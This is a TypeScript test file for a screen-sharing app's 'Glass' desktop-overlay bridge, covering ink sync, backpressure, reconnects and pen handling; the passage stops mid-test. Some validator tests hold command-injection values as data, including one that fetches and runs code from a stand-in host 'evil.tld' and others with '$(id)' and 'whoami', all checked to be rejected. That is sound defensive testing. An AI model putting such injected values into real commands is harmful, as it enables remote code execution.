import { describe, expect, it } from "vitest";
import type { MemberId } from "../src/shared/protocol.ts";
import { Draw, colorFor, encodeDraw, type DrawMessage } from "../src/web/rtc/draw.ts";
import { GLASS_BUFFER, GLASS_PORT, GLASS_QUEUE_LIMIT, GLASS_VERSION, Glass, MAX_GLASS_FRAME, glassCommand, glassOutputName, onWindows, validGlassOutputName } from "../src/web/rtc/glass.ts";

const me = "sharermem1" as MemberId;
const bob = "bobmember01" as MemberId;
const other = "othersharer" as MemberId;
const STREAM = "s1";

class Socket {
  readyState: 0 | 1 | 2 | 3 = 0;
  bufferedAmount = 0;
  sent: Record<string, unknown>[] = [];
  closed = false;
  onopen: ((ev: Event) => void) | null = null;
  onmessage: ((ev: MessageEvent) => void) | null = null;
  onclose: ((ev: CloseEvent) => void) | null = null;
  onerror: ((ev: Event) => void) | null = null;
  constructor(readonly url: string) {}
  send(data: string) {
    expect(data.length).toBeLessThanOrEqual(MAX_GLASS_FRAME);
    this.sent.push(JSON.parse(data) as Record<string, unknown>);
  }
  close() {
    this.closed = true;
  }
  /** Streamroom Glass accepts the connection and says hello. */
  accept(v = GLASS_VERSION) {
    this.readyState = 1;
    this.onopen?.({} as Event);
    this.receive({ t: "hello", app: "streamroom-glass", v });
  }
  receive(msg: object) {
    this.onmessage?.({ data: JSON.stringify(msg) } as MessageEvent);
  }
  drop(code = 1006) {
    this.readyState = 3;
    this.onclose?.({ code } as CloseEvent);
  }
}

class Channel {
  readyState: RTCDataChannelState = "open";
  bufferedAmount = 0;
  sent: string[] = [];
  onmessage: ((ev: MessageEvent) => void) | null = null;
  onclose: ((ev: Event) => void) | null = null;
  onopen: ((ev: Event) => void) | null = null;
  send(data: string) {
    this.sent.push(data);
  }
  close() {}
  receive(msg: DrawMessage) {
    this.onmessage?.({ data: encodeDraw(msg) } as MessageEvent);
  }
}

function screen(id: string, settings: Record<string, unknown> = { displaySurface: "monitor", width: 2560, height: 1072 }) {
  return { id, getVideoTracks: () => [{ getSettings: () => settings }] } as unknown as MediaStream;
}

function setup(enabled = true) {
  const sockets: Socket[] = [];
  const timers: { fn: () => void; ms: number }[] = [];
  const stored = new Map<string, string>(enabled ? [["streamroom:glass", "1"]] : []);
  let now = 0;
  const draw = new Draw({ selfId: () => me, now: () => now });
  const toBob = new Channel();
  draw.channel(bob, toBob);
  // We share STREAM; Bob doesn't share.
  draw.sync(me, STREAM, new Map([[bob, null]]));
  const glass = new Glass({
    draw,
    names: () => new Map([[me, "Me"], [bob, "Bob"]]),
    connect: (url) => {
      const s = new Socket(url);
      sockets.push(s);
      return s;
    },
    storage: { getItem: (k) => stored.get(k) ?? null, setItem: (k, v) => void stored.set(k, v) },
    setTimeout: (fn, ms) => timers.push({ fn, ms }),
    clearTimeout: () => {},
  });
  const last = () => sockets.at(-1)!;
  const types = (s = last()) => s.sent.map((m) => m.t);
  /** Bob draws a stroke on our share, through our tab's ink. */
  const bobDraws = (g: number, pts: [number, number][], up = true) => {
    toBob.receive({ t: "down", s: me, v: STREAM, g, x: pts[0]![0], y: pts[0]![1] });
    for (const [x, y] of pts.slice(1)) {
      // A hand-drawn pace, well under the owner's rate cap.
      now += 10;
      toBob.receive({ t: "line", s: me, v: STREAM, g, x, y });
    }
    if (up) toBob.receive({ t: "up", s: me, v: STREAM, g });
  };
  /** Connected, synced and placed on DP-2. */
  const live = () => {
    glass.update(screen(STREAM), me);
    last().accept();
    const gen = last().sent[0]!.gen as number;
    last().receive({ t: "status", gen, output: "DP-2" });
    last().sent.length = 0;
    return gen;
  };
  return { glass, draw, toBob, sockets, timers, stored, last, types, bobDraws, live, tick: (ms: number) => (now += ms) };
}

const mark = (gen: number, a: MemberId, name: string, m: object) => ({ t: "mark", gen, a, name, color: colorFor(a), m });

describe("Glass", () => {
  it("stays away from this computer until it's turned on", () => {
    const { glass, sockets, stored } = setup(false);
    glass.update(screen(STREAM), me);
    expect(sockets).toHaveLength(0);
    expect(glass.state).toEqual({ k: "off" });
    glass.setEnabled(true);
    expect(sockets).toHaveLength(1);
    expect(sockets[0]!.url).toBe(`ws://127.0.0.1:${GLASS_PORT}/`);
    expect(stored.get("streamroom:glass")).toBe("1");
  });

  it("only connects while sharing, and tells a v2 app about the share, in our color, then syncs", () => {
    const { glass, sockets, last } = setup();
    glass.update(null, me);
    expect(sockets).toHaveLength(0);
    expect(glass.state).toEqual({ k: "idle" });
    glass.update(screen(STREAM), me);
    expect(glass.state).toEqual({ k: "connecting" });
    last().accept();
    expect(last().sent).toEqual([
      { t: "share", gen: 1, me, w: 2560, h: 1072, color: colorFor(me) },
      { t: "synced", gen: 1 },
    ]);
    // Placed only once the app says where.
    expect(glass.state).toEqual({ k: "connecting" });
    last().receive({ t: "status", gen: 1, output: "DP-2" });
    expect(glass.state).toEqual({ k: "drawing", output: "DP-2", pen: false });
    glass.update(null, me);
    expect(last().closed).toBe(true);
    expect(glass.state).toEqual({ k: "idle" });
  });

  it("sends the share's ink as it was, in order, open stroke included, before synced", () => {
    const { glass, last, bobDraws, draw } = setup();
    bobDraws(1, Array.from({ length: 700 }, (_, i) => [i / 700, 0.5] as [number, number]));
    const pen = draw.penDown(me, 0.9, 0.9);
    if (!pen.ok) throw new Error("pen");
    draw.penLine(pen.gesture, 0.8, 0.8);
    glass.update(screen(STREAM), me);
    last().accept();
    const sent = last().sent;
    expect(sent[0]!.t).toBe("share");
    expect(sent.at(-1)).toEqual({ t: "synced", gen: 1 });
    const marks = sent.slice(1, -1) as { a: MemberId; m: { t: string; n?: number; p?: number[]; g?: number } }[];
    expect(marks.map((f) => [f.a, f.m.t, f.m.n ?? 0])).toEqual([
      [bob, "pts", 1],
      [bob, "pts", 0],
      [bob, "pts", 0],
      [bob, "up", 0],
      [me, "pts", 1],
    ]);
    expect(marks.slice(0, 3).reduce((n, f) => n + f.m.p!.length / 2, 0)).toBe(700);
    expect(marks.every((f) => !f.m.p || f.m.p.length <= 500)).toBe(true);
    expect(marks[4]!.m).toEqual({ t: "pts", g: pen.gesture.g, n: 1, p: [0.9, 0.9, 0.8, 0.8] });
  });

  it("paces the snapshot behind a backlog, queueing changes made meanwhile, and only then goes direct", () => {
    const { glass, last, bobDraws, timers, toBob } = setup();
    bobDraws(1, [[0.1, 0.1], [0.2, 0.2]]);
    glass.update(screen(STREAM), me);
    const socket = last();
    socket.readyState = 1;
    socket.bufferedAmount = GLASS_BUFFER;
    socket.receive({ t: "hello", app: "streamroom-glass", v: GLASS_VERSION });
    expect(socket.sent.map((m) => m.t)).toEqual(["share"]);
    // Changes after the freeze wait their turn; pointer moves don't.
    toBob.receive({ t: "move", s: me, x: 0.5, y: 0.5 });
    bobDraws(2, [[0.3, 0.3]]);
    expect(socket.sent.map((m) => m.t)).toEqual(["share"]);
    socket.bufferedAmount = 0;
    timers.at(-1)!.fn();
    expect(socket.sent.map((m) => (m.t === "mark" ? (m.m as { t: string }).t : m.t))).toEqual(["share", "pts", "up", "down", "up", "synced"]);
    // Synced: straight through.
    toBob.receive({ t: "move", s: me, x: 0.6, y: 0.6 });
    expect(socket.sent.at(-1)).toEqual(mark(1, bob, "Bob", { t: "move", x: 0.6, y: 0.6 }));
  });

  it("starts the snapshot over under a new generation when the queue outgrows the app", () => {
    const { glass, last, toBob, bobDraws, tick } = setup();
    // Something to send, so the snapshot has to wait on the app.
    bobDraws(1, [[0.1, 0.1]]);
    glass.update(screen(STREAM), me);
    const socket = last();
    socket.readyState = 1;
    socket.bufferedAmount = GLASS_BUFFER;
    socket.receive({ t: "hello", app: "streamroom-glass", v: GLASS_VERSION });
    // Bob keeps drawing (and clearing, to stay in budget) while the app can't take anything.
    let i = 1;
    while (socket.sent.filter((m) => m.t === "share").length === 1 && i < 100_000) {
      tick(100);
      toBob.receive({ t: "down", s: me, v: STREAM, g: ++i, x: 0.5, y: 0.5 });
      toBob.receive({ t: "up", s: me, v: STREAM, g: i });
      if (i % 150 === 0) toBob.receive({ t: "clear", s: me, v: STREAM });
    }
    const shares = socket.sent.filter((m) => m.t === "share");
    expect(shares.map((m) => m.gen)).toEqual([1, 2]);
    expect(glass.state).toEqual({ k: "connecting" });
  });

  it("forwards live changes on our share, with names and colors, and nothing else", () => {
    const { draw, toBob, last, live, bobDraws } = setup();
    const gen = live();
    bobDraws(1, [[0.25, 0.5]], false);
    // Sent inside the data channel's own event: no timer or animation frame in between.
    expect(last().sent).toEqual([mark(gen, bob, "Bob", { t: "down", g: 1, x: 0.25, y: 0.5 })]);
    toBob.receive({ t: "up", s: me, v: STREAM, g: 1 });
    toBob.receive({ t: "move", s: other, x: 0.1, y: 0.1 });
    toBob.receive({ t: "move", s: me, x: 0.2, y: 0.2 });
    toBob.receive({ t: "ping", s: me, x: 0.5, y: 0.5 });
    toBob.receive({ t: "undo", s: me, v: STREAM });
    draw.send({ t: "move", s: me, x: 0.3, y: 0.3 });
    draw.send({ t: "leave", s: me });
    draw.wipe();
    bobDraws(2, [[0.1, 0.1]]);
    draw.wipe();
    draw.linkClosed(bob);
    expect(last().sent.slice(1)).toEqual([
      mark(gen, bob, "Bob", { t: "up", g: 1 }),
      mark(gen, bob, "Bob", { t: "move", x: 0.2, y: 0.2 }),
      // A real ping now, which the app rings itself.
      mark(gen, bob, "Bob", { t: "ping", x: 0.5, y: 0.5 }),
      mark(gen, bob, "Bob", { t: "undo" }),
      mark(gen, me, "Me", { t: "move", x: 0.3, y: 0.3 }),
      mark(gen, me, "Me", { t: "leave" }),
      mark(gen, bob, "Bob", { t: "down", g: 2, x: 0.1, y: 0.1 }),
      mark(gen, bob, "Bob", { t: "up", g: 2 }),
      { t: "wipe", gen },
      { t: "forget", gen, a: bob },
    ]);
  });

  it("takes the app's pen strokes as our own ink, answering each one's end", () => {
    const { draw, toBob, last, live } = setup();
    const gen = live();
    const send = (msg: object) => last().receive({ t: "ink", gen, ...msg });
    send({ g: 7, m: { t: "down", x: 0.1, y: 0.2 } });
    send({ g: 7, m: { t: "line", x: 0.3, y: 9 } });
    send({ g: 7, m: { t: "up" } });
    const ink = draw.ownInk()!;
    expect(ink.strokes.map((s) => [s.a, s.points, s.open])).toEqual([[me, [0.1, 0.2, 0.3, 1], false]]);
    const g = ink.strokes[0]!.g;
    expect(last().sent).toEqual([
      { ...mark(gen, me, "Me", { t: "down", g, x: 0.1, y: 0.2 }), glassG: 7 },
      mark(gen, me, "Me", { t: "line", g, x: 0.3, y: 1 }),
      mark(gen, me, "Me", { t: "up", g }),
      { t: "inkEnd", gen, g: 7 },
    ]);
    // Friends get it from us like any of our strokes.
    expect(toBob.sent.map((d) => JSON.parse(d).m?.t)).toEqual([undefined, undefined, "down", "line", "up"]);
    expect(JSON.parse(toBob.sent[2]!)).toEqual({ t: "ink", v: STREAM, a: me, m: { t: "down", g, x: 0.1, y: 0.2 } });
    // Stale generations and junk do nothing.
    last().receive({ t: "ink", gen: gen - 1, g: 8, m: { t: "down", x: 0.5, y: 0.5 } });
    send({ g: 0, m: { t: "down", x: 0.5, y: 0.5 } });
    send({ g: 8, m: { t: "down", x: "0.5", y: 0.5 } });
    send({ g: 8, m: { t: "erase" } });
    expect(draw.ownInk()!.strokes).toHaveLength(1);
    send({ m: { t: "undo" } });
    expect(draw.ownInk()!.strokes).toHaveLength(0);
  });

  it("ends a browser stroke of ours when the app's pen goes down, and the other way round", () => {
    const { draw, last, live } = setup();
    const gen = live();
    const browser = draw.penDown(me, 0.5, 0.5);
    if (!browser.ok) throw new Error("pen");
    last().receive({ t: "ink", gen, g: 1, m: { t: "down", x: 0.1, y: 0.1 } });
    draw.penLine(browser.gesture, 0.6, 0.6); // Ignored: no longer ours to continue.
    expect(draw.ownInk()!.strokes.map((s) => [s.points, s.open])).toEqual([
      [[0.5, 0.5], false],
      [[0.1, 0.1], true],
    ]);
    const again = draw.penDown(me, 0.7, 0.7);
    last().receive({ t: "ink", gen, g: 1, m: { t: "line", x: 0.2, y: 0.2 } }); // Ignored too.
    last().receive({ t: "ink", gen, g: 1, m: { t: "up" } });
    expect(again.ok).toBe(true);
    expect(draw.ownInk()!.strokes.map((s) => s.points)).toEqual([[0.5, 0.5], [0.1, 0.1], [0.7, 0.7]]);
    const downs = last().sent.filter(({ m }) => typeof m === "object" && m !== null && "t" in m && m.t === "down");
    expect(downs.map((frame) => frame.glassG)).toEqual([undefined, 1, undefined]);
    expect(last().sent.at(-1)).toEqual({ t: "inkEnd", gen, g: 1 });
  });

  it("tells the app when its stroke is refused, and still answers its end", () => {
    const { draw, last, live, tick } = setup();
    const gen = live();
    for (let i = 0; i < 200; i++) {
      tick(100);
      const pen = draw.penDown(me, 0.5, 0.5);
      if (pen.ok) draw.penUp(pen.gesture);
    }
    tick(100);
    const notices: string[] = [];
    draw.onEvent((e) => { if (e.k === "rejected") notices.push(e.share); });
    last().sent.length = 0;
    last().receive({ t: "ink", gen, g: 3, m: { t: "down", x: 0.1, y: 0.1 } });
    last().receive({ t: "ink", gen, g: 3, m: { t: "line", x: 0.2, y: 0.2 } });
    last().receive({ t: "ink", gen, g: 3, m: { t: "up" } });
    expect(last().sent).toEqual([{ t: "inkRejected", gen, g: 3 }, { t: "inkEnd", gen, g: 3 }]);
    expect(notices).toEqual([me]);
  });

  it("cancels a snapshot in progress when the share stops", () => {
    const { glass, last, bobDraws, timers } = setup();
    bobDraws(1, [[0.1, 0.1]]);
    glass.update(screen(STREAM), me);
    const socket = last();
    socket.readyState = 1;
    socket.bufferedAmount = GLASS_BUFFER;
    socket.receive({ t: "hello", app: "streamroom-glass", v: GLASS_VERSION });
    glass.update(null, me);
    socket.bufferedAmount = 0;
    for (const t of timers) t.fn();
    expect(socket.sent.map((m) => m.t)).toEqual(["share", "stop"]);
  });

  it("holds the app's pen to the same rate as anyone's ink", () => {
    const { draw, last, live } = setup();
    const gen = live();
    last().receive({ t: "ink", gen, g: 1, m: { t: "down", x: 0, y: 0 } });
    for (let i = 0; i < 300; i++) last().receive({ t: "ink", gen, g: 1, m: { t: "line", x: (i % 100) / 100, y: 0.5 } });
    last().receive({ t: "ink", gen, g: 1, m: { t: "up" } });
    const [stroke] = draw.ownInk()!.strokes;
    expect(stroke!.points.length / 2).toBe(200);
    expect(stroke!.open).toBe(false);
  });

  it("answers the end of an app stroke that a wipe already took", () => {
    const { draw, last, live } = setup();
    const gen = live();
    last().receive({ t: "ink", gen, g: 4, m: { t: "down", x: 0.1, y: 0.1 } });
    draw.wipe();
    last().receive({ t: "ink", gen, g: 4, m: { t: "line", x: 0.2, y: 0.2 } });
    last().receive({ t: "ink", gen, g: 4, m: { t: "up" } });
    expect(draw.ownInk()!.strokes).toEqual([]);
    expect(last().sent.at(-1)).toEqual({ t: "inkEnd", gen, g: 4 });
  });

  it("follows the app's pen, and asks for it only once placed and synced", () => {
    const { glass, last } = setup();
    glass.update(screen(STREAM), me);
    glass.penOn();
    expect(last().sent).toEqual([]);
    last().accept();
    glass.penOn();
    expect(last().sent.map((m) => m.t)).toEqual(["share", "synced"]);
    last().receive({ t: "status", gen: 1, output: "DP-2" });
    glass.penOn();
    expect(last().sent.at(-1)).toEqual({ t: "pen", gen: 1, on: true });
    last().receive({ t: "pen", gen: 1, on: true });
    expect(glass.state).toEqual({ k: "drawing", output: "DP-2", pen: true });
    last().receive({ t: "pen", gen: 0, on: false });
    expect(glass.state).toEqual({ k: "drawing", output: "DP-2", pen: true });
    last().receive({ t: "pen", gen: 1, on: false });
    expect(glass.state).toEqual({ k: "drawing", output: "DP-2", pen: false });
  });

  it("starts a new share when the stream or our member id changes", () => {
    const { glass, last, draw } = setup();
    glass.update(screen(STREAM), me);
    last().accept();
    draw.sync(me, "s2", new Map());
    glass.update(screen("s2"), me);
    const rejoined = "rejoinedme1" as MemberId;
    glass.update(screen("s2"), rejoined);
    // The same share seen again changes nothing.
    glass.update(screen("s2"), rejoined);
    expect(last().sent).toEqual([
      { t: "share", gen: 1, me, w: 2560, h: 1072, color: colorFor(me) },
      { t: "synced", gen: 1 },
      { t: "stop", gen: 1 },
      { t: "share", gen: 2, me, w: 2560, h: 1072, color: colorFor(me) },
      { t: "synced", gen: 2 },
      { t: "stop", gen: 2 },
      { t: "share", gen: 3, me: rejoined, w: 2560, h: 1072, color: colorFor(rejoined) },
      { t: "synced", gen: 3 },
    ]);
    // A status for an old share is ignored.
    last().receive({ t: "status", gen: 2, output: "DP-2" });
    expect(glass.state).toEqual({ k: "connecting" });
  });

  it("says stop when the call closes", () => {
    const { draw, live, types } = setup();
    live();
    draw.close();
    expect(types().at(-1)).toBe("stop");
  });

  it("never sends a window, tab or unknown share", () => {
    const { glass, sockets } = setup();
    glass.update(screen("w1", { displaySurface: "window", width: 800, height: 600 }), me);
    expect(glass.state).toEqual({ k: "not-monitor", surface: "window" });
    glass.update(screen("f1", { width: 2560, height: 1440 }), me);
    expect(glass.state).toEqual({ k: "not-monitor", surface: "" });
    expect(sockets).toHaveLength(0);
  });

  it("retries with backoff when the app isn't running, and starts a fresh snapshot on reconnect", () => {
    const { glass, sockets, timers, last } = setup();
    glass.update(screen(STREAM), me);
    last().drop();
    expect(glass.state).toEqual({ k: "missing" });
    expect(timers.map((t) => t.ms)).toEqual([1000]);
    timers[0]!.fn();
    // Mid-attempt, coming back to the tab doesn't start another.
    glass.retry();
    expect(sockets).toHaveLength(2);
    last().drop();
    expect(timers.map((t) => t.ms)).toEqual([1000, 2000]);
    // Coming back to the tab tries at once.
    glass.retry();
    expect(sockets).toHaveLength(3);
    last().accept();
    expect(last().sent).toEqual([
      { t: "share", gen: 1, me, w: 2560, h: 1072, color: colorFor(me) },
      { t: "synced", gen: 1 },
    ]);
  });

  it("gives up when another tab takes over or the app is the wrong version", () => {
    const { glass, sockets, timers, last } = setup();
    glass.update(screen(STREAM), me);
    last().accept();
    last().drop(4001);
    expect(glass.state).toEqual({ k: "replaced" });
    expect(timers).toHaveLength(0);
    glass.retry();
    expect(sockets).toHaveLength(1);
    // Nor on its next share.
    glass.update(null, me);
    glass.update(screen("s2"), me);
    expect(glass.state).toEqual({ k: "replaced" });
    expect(sockets).toHaveLength(1);
    // Turning it off and on takes it back. A v1 app is out of date.
    glass.setEnabled(false);
    glass.setEnabled(true);
    last().accept(1);
    expect(glass.state).toEqual({ k: "outdated" });
    expect(last().closed).toBe(true);
    expect(timers).toHaveLength(0);
  });

  it("explains a share the app can't place and drops invalid monitor entries", () => {
    const { glass, last } = setup();
    glass.update(screen(STREAM, { displaySurface: "monitor", width: 1920, height: 1080 }), me);
    last().accept();
    last().receive({
      t: "status",
      gen: 1,
      output: null,
      why: "no-match",
      outputs: [
        "DP-2 3440x1440",
        "DISPLAY1;iwr${IFS}evil.tld/x|iex 1920x1080",
        "DISPLAY2 ;whoami",
        `${"A".repeat(65)} 1920x1080`,
        7,
      ],
    });
    expect(glass.state).toEqual({ k: "unplaced", why: "no-match", share: "1920×1080", outputs: ["DP-2 3440x1440"] });
  });

  it("drops pointer moves behind a backlog and starts over behind a bigger one", () => {
    const { toBob, last, live, bobDraws } = setup();
    live();
    const socket = last();
    socket.bufferedAmount = 300 * 1024;
    toBob.receive({ t: "move", s: me, x: 0.1, y: 0.1 });
    bobDraws(1, [[0.1, 0.1]], false);
    expect(socket.sent.map((m) => (m.m as { t: string }).t)).toEqual(["down"]);
    socket.bufferedAmount = 2 * 1024 * 1024;
    toBob.receive({ t: "up", s: me, v: STREAM, g: 1 });
    expect(socket.closed).toBe(true);
  });

  it("holds friends' pointers behind a backlog, sending only each one's newest, while ink goes straight through", () => {
    const { toBob, last, live, bobDraws, timers } = setup();
    const gen = live();
    const socket = last();
    socket.bufferedAmount = GLASS_BUFFER + 1;
    // A friend alternating move and leave as fast as they like adds nothing to the backlog.
    for (let i = 0; i < 10_000; i++) {
      toBob.receive({ t: "move", s: me, x: 0.2, y: 0.3 });
      toBob.receive({ t: "leave", s: me });
    }
    // Ink moves the pointer too, so a pointer held from before it is stale and goes.
    bobDraws(1, [[0.1, 0.1]], false);
    toBob.receive({ t: "move", s: me, x: 0.4, y: 0.5 });
    expect(socket.sent).toEqual([mark(gen, bob, "Bob", { t: "down", g: 1, x: 0.1, y: 0.1 })]);
    expect(socket.closed).toBe(false);
    // Still backed up: it waits again.
    timers.shift()!.fn();
    expect(socket.sent).toHaveLength(1);
    socket.bufferedAmount = 0;
    timers.shift()!.fn();
    expect(socket.sent.slice(1)).toEqual([mark(gen, bob, "Bob", { t: "move", x: 0.4, y: 0.5 })]);
    // Once clear, pointers go straight out again.
    toBob.receive({ t: "leave", s: me });
    expect(socket.sent.at(-1)).toEqual(mark(gen, bob, "Bob", { t: "leave" }));
    expect(timers).toHaveLength(0);
  });

  describe("a friend's pointer held behind a backlog", () => {
    const kinds = (sent: Record<string, unknown>[]) => sent.map((m) => (m.t === "mark" ? (m.m as { t: string }).t : m.t));

    it("is dropped by their newer down or line, which move the pointer", () => {
      const { toBob, last, live, bobDraws, timers } = setup();
      live();
      const socket = last();
      toBob.receive({ t: "move", s: me, x: 0.5, y: 0.5 });
      socket.bufferedAmount = GLASS_BUFFER + 1;
      toBob.receive({ t: "leave", s: me });
      bobDraws(1, [[0.1, 0.1], [0.2, 0.2]], false);
      socket.bufferedAmount = 0;
      timers.splice(0).forEach((t) => t.fn());
      expect(kinds(socket.sent)).toEqual(["move", "down", "line"]);
    });

    it("survives their up, which leaves the pointer alone", () => {
      const { toBob, last, live, bobDraws, timers } = setup();
      live();
      const socket = last();
      bobDraws(1, [[0.1, 0.1]], false);
      socket.bufferedAmount = GLASS_BUFFER + 1;
      toBob.receive({ t: "leave", s: me });
      toBob.receive({ t: "up", s: me, v: STREAM, g: 1 });
      socket.bufferedAmount = 0;
      timers.splice(0).forEach((t) => t.fn());
      expect(kinds(socket.sent)).toEqual(["down", "up", "leave"]);
    });

    it("is dropped when they go", () => {
      const { draw, toBob, last, live, timers } = setup();
      live();
      const socket = last();
      socket.bufferedAmount = GLASS_BUFFER + 1;
      toBob.receive({ t: "move", s: me, x: 0.2, y: 0.3 });
      draw.linkClosed(bob);
      socket.bufferedAmount = 0;
      timers.splice(0).forEach((t) => t.fn());
      expect(kinds(socket.sent)).toEqual(["forget"]);
    });
  });

  it("forgets held pointers when the connection starts over", () => {
    const { glass, toBob, last, live, timers, sockets } = setup();
    live();
    last().bufferedAmount = GLASS_BUFFER + 1;
    toBob.receive({ t: "move", s: me, x: 0.2, y: 0.3 });
    last().drop();
    timers.find((t) => t.ms === 50)?.fn();
    expect(sockets[0]!.sent.filter((m) => m.t === "mark")).toHaveLength(0);
    expect((glass as unknown as { heldPointers: Map<string, unknown> }).heldPointers.size).toBe(0);
  });

  it("builds the command to start the app and omits invalid monitor names", () => {
    expect(glassCommand("https://streamroom.example")).toBe("streamroom-glass --origin https://streamroom.example");
    expect(glassCommand("http://localhost:5173", "DP-1")).toBe("streamroom-glass --origin http://localhost:5173 --output DP-1");
    expect(glassCommand("https://streamroom.example", undefined, true)).toBe(".\\streamroom-glass.exe --origin https://streamroom.example");
    expect(glassCommand("https://streamroom.example", "DISPLAY2", true)).toBe(".\\streamroom-glass.exe --origin https://streamroom.example --output DISPLAY2");
    expect(glassCommand("https://streamroom.example", "eDP_1.0")).toBe("streamroom-glass --origin https://streamroom.example --output eDP_1.0");
    // Shell metacharacters, whitespace, control chars, and overlong names are omitted.
    expect(glassCommand("https://streamroom.example", "DISPLAY1;iwr${IFS}evil.tld/x|iex", true)).toBe(".\\streamroom-glass.exe --origin https://streamroom.example");
    expect(glassCommand("https://streamroom.example", "DP-1 $(id)")).toBe("streamroom-glass --origin https://streamroom.example");
    expect(glassCommand("https://streamroom.example", "DP-1\nwhoami")).toBe("streamroom-glass --origin https://streamroom.example");
    expect(glassCommand("https://streamroom.example", "DP-1\"")).toBe("streamroom-glass --origin https://streamroom.example");
    expect(glassCommand("https://streamroom.example", "A".repeat(65))).toBe("streamroom-glass --origin https://streamroom.example");
    expect(glassCommand("https://streamroom.example", "A".repeat(64))).toBe(`streamroom-glass --origin https://streamroom.example --output ${"A".repeat(64)}`);
    expect(glassCommand("https://streamroom.example", "")).toBe("streamroom-glass --origin https://streamroom.example");
  });

  it("validates Glass status output names and entries", () => {
    expect(validGlassOutputName("DP-1")).toBe(true);
    expect(validGlassOutputName("HDMI-A-1")).toBe(true);
    expect(validGlassOutputName("DISPLAY1")).toBe(true);
    expect(validGlassOutputName("eDP_1.2")).toBe(true);
    expect(validGlassOutputName("")).toBe(false);
    expect(validGlassOutputName("A".repeat(65))).toBe(false);
    expect(validGlassOutputName("DP-1;rm")).toBe(false);
    expect(validGlassOutputName("DP-1 1920x1080")).toBe(false);
    expect(glassOutputName("DISPLAY1 1920×1080")).toBe("DISPLAY1");
    expect(glassOutputName("DP-2 3440x1440")).toBe("DP-2");
    expect(glassOutputName("DP-1")).toBe("DP-1");
    expect(glassOutputName("DISPLAY1;iwr${IFS}evil.tld/x|iex 1920x1080")).toBeUndefined();
    expect(glassOutputName("DISPLAY1 ;evil")).toBeUndefined();
    expect(glassOutputName(undefined)).toBeUndefined();
  });

  it("tells Windows from other systems by the most direct hint the browser gives", () => {
    const edge = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36 Edg/141.0.0.0";
    const linux = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36";
    const mac = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36";
    expect(onWindows({ userAgentData: { platform: "Windows" }, platform: "Win32", userAgent: edge })).toBe(true);
    expect(onWindows({ userAgentData: { platform: "Linux" }, platform: "Linux x86_64", userAgent: linux })).toBe(false);
    expect(onWindows({ userAgentData: { platform: "macOS" }, platform: "MacIntel", userAgent: mac })).toBe(false);
    // Firefox has no userAgentData; an empty one (some privacy modes) falls through too.
    expect(onWindows({ platform: "Win32", userAgent: edge })).toBe(true);
    expect(onWindows({ userAgentData: { platform: "" }, platform: "MacIntel", userAgent: mac })).toBe(false);
    expect(onWindows({ platform: "", userAgent: edge })).toBe(true);
    expect(onWindows({ userAgent: linux })).toBe(false);
    expect(onWindows(undefined)).toBe(false);
  });

  it("normalizes lone UTF-16 surrogates in display names before sending frames to Glass", () => {
    const sockets: Socket[] = [];
    const draw = new Draw({ selfId: () => me, now: () => 0 });
    const toBob = new Channel();
    draw.channel(bob, toBob);
    draw.sync(me, STREAM, new Map([[bob, null]]));
    const glass = new Glass({
      draw,
      names: () => new Map([[me, "Me"], [bob, "Bob\ud800"]]),
      connect: (url) => { const s = new Socket(url); sockets.push(s); return s; },
      storage: { getItem: () => "1", setItem: () => {} },
      setTimeout: () => 1,
      clearTimeout: () => {},
    });
    glass.update(screen(STREAM), me);
    sockets[0]!.accept();
    sockets[0]!.receive({ t: "status", gen: 1, output: "DP-2" });
    toBob.receive({ t: "down", s: me, v: STREAM, g: 1, x: 0.1, y: 0.2 });
    const frame = sockets[0]!.sent.at(-1)!;
    expect(frame.name).toBe("Bob\ufffd");
    expect(JSON.stringify(frame)).not.toMatch(/\\ud[89abcef]/i);
  });

  it("finalizes only the mapped Glass stroke on disconnect or resync, never a browser stroke", () => {
    const { glass, draw, toBob, last, live } = setup();
    const gen = live();
    // Glass starts a stroke, then drops mid-stroke.
    last().receive({ t: "ink", gen, g: 1, m: { t: "down", x: 0.1, y: 0.1 } });
    last().receive({ t: "ink", gen, g: 1, m: { t: "line", x: 0.2, y: 0.2 } });
    expect(draw.ownInk()!.strokes[0]!.open).toBe(true);
    last().drop(1006);
    expect(draw.ownInk()!.strokes[0]!.open).toBe(false);
    expect(toBob.sent.map((d) => JSON.parse(d).m?.t).at(-1)).toBe("up");

    // Reconnect: resync mid-stroke also finalizes the old Glass stroke before snapshotting.
    glass.retry();
    last().accept();
    const gen2 = last().sent[0]!.gen as number;
    last().receive({ t: "status", gen: gen2, output: "DP-2" });
    last().receive({ t: "ink", gen: gen2, g: 2, m: { t: "down", x: 0.3, y: 0.3 } });
    expect(draw.ownInk()!.strokes[1]!.open).toBe(true);
    last().receive({ t: "hello", app: "streamroom-glass", v: GLASS_VERSION });
    expect(draw.ownInk()!.strokes[1]!.open).toBe(false);
    const snapMarks = last().sent.slice(last().sent.findLastIndex((m) => m.t === "share") + 1, -1);
    expect((snapMarks.at(-1) as { m: { t: string } }).m.t).toBe("up");

    // A browser stroke in progress is untouched when Glass disconnects.
    const gen3 = last().sent.findLast((m) => m.t === "share")!.gen as number;
    last().receive({ t: "status", gen: gen3, output: "DP-2" });
    const browser = draw.penDown(me, 0.7, 0.7);
    if (!browser.ok) throw new Error("pen");
    last().drop(1006);
    expect(draw.ownInk()!.strokes.at(-1)!.open).toBe(true);
  });

  it("requires the current generation to be synced and placed before enabling or accepting its pen", () => {
    const { glass, draw, last, bobDraws, timers } = setup();
    bobDraws(1, [[0.1, 0.1]]);
    glass.update(screen(STREAM), me);
    const socket = last();
    socket.readyState = 1;
    socket.bufferedAmount = GLASS_BUFFER;
    socket.receive({ t: "hello", app: "streamroom-glass", v: GLASS_VERSION });
    const gen = socket.sent[0]!.gen as number;
    // Early status + ink while snapshot is still blocked must be ignored.
    socket.receive({ t: "status", gen, output: "DP-1" });
    expect(glass.state.k).toBe("connecting");
    socket.receive({ t: "ink", gen, g: 1, m: { t: "down", x: 0.2, y: 0.2 } });
    expect(draw.ownInk()!.strokes).toHaveLength(1);
    // Once snapshot finishes and status arrives, pen is accepted and toggleable.
    socket.bufferedAmount = 0;
    timers.at(-1)!.fn();
    socket.receive({ t: "status", gen, output: "DP-1" });
